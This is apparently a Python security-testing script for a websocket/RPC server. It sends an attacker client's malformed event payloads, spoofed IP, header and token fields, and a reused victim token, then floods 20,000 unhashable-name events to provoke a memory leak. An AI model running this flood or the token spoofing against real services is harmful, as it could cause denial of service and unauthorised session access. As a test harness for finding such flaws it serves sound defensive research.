import asyncio, json, time, sys
from rawlib import *

async def rpc(c, name, payload=None, timeout=10):
    rid = "q%d" % int(time.time()*1e6)
    t = time.time()
    await c.ev(name, payload, rid=rid)
    while time.time() - t < timeout:
        for m in reversed(c.msgs[-50:]):
            for r in m.get("results") or []:
                if r["id"] == rid and (r.get("done") or "error" in r):
                    return r.get("value", r.get("error")), time.time() - t
        await asyncio.sleep(0.005)
    return "TIMEOUT", timeout

async def main():
    v = await Client("victim").connect()
    print("baseline stats", await rpc(v, "stats"))
    a = await Client("attacker").connect()
    # 1 malformed shapes
    shapes = {
      "name_list": {"name": [1], "payload": {}},
      "name_dict": {"name": {"a": 1}, "payload": {}},
      "name_int": {"name": 5},
      "name_none": {"name": None},
      "no_name": {"payload": {}},
      "router_list": {"name": A + ".inc", "router_data": [1]},
      "router_str": {"name": A + ".inc", "router_data": "x"},
      "path_int": {"name": A + ".inc", "router_data": {"pathname": 5}},
      "path_list": {"name": A + ".inc", "router_data": {"pathname": ["a"]}},
      "query_str": {"name": A + ".inc", "router_data": {"pathname": "/", "query": "zzz"}},
      "headers_spoof": {"name": A + ".inc", "router_data": {"pathname": "/", "headers": {"x": "y"}, "ip": "6.6.6.6", "token": v.token, "sid": "zz"}},
      "id_int": {"name": A + ".inc", "id": 5},
      "id_long": {"name": A + ".inc", "id": "x"*100},
      "id_empty": {"name": A + ".inc", "id": ""},
      "not_dict": [1, 2],
      "string": "hello",
      "string_json": json.dumps({"name": A + ".inc"}),
      "none": None,
      "token_field": {"name": A + ".inc", "token": v.token},
    }
    for label, raw in shapes.items():
        try:
            await a.ev(None, raw=raw)
        except Exception as e:
            print(label, "emit exc", e)
        await asyncio.sleep(0.15)
        if not a.sio.connected:
            print(label, "ATTACKER DISCONNECTED"); a = await Client("attacker").connect()
    print("after shapes attacker count", a.app().get("count_rx_state_"), "victim count", v.app().get("count_rx_state_"))
    print("stats", await rpc(v, "stats"))
    # leak: unhashable name x N
    for i in range(20000):
        await a.ev(None, raw={"name": [i], "payload": {}, "id": "L%d" % i})
    await asyncio.sleep(3)
    print("after 20k unhashable names:", await rpc(v, "stats"))
    await a.close(); await asyncio.sleep(1)
    print("after attacker disconnect:", await rpc(v, "stats"))
    await v.close()
if __name__ == "__main__":
    asyncio.run(main())
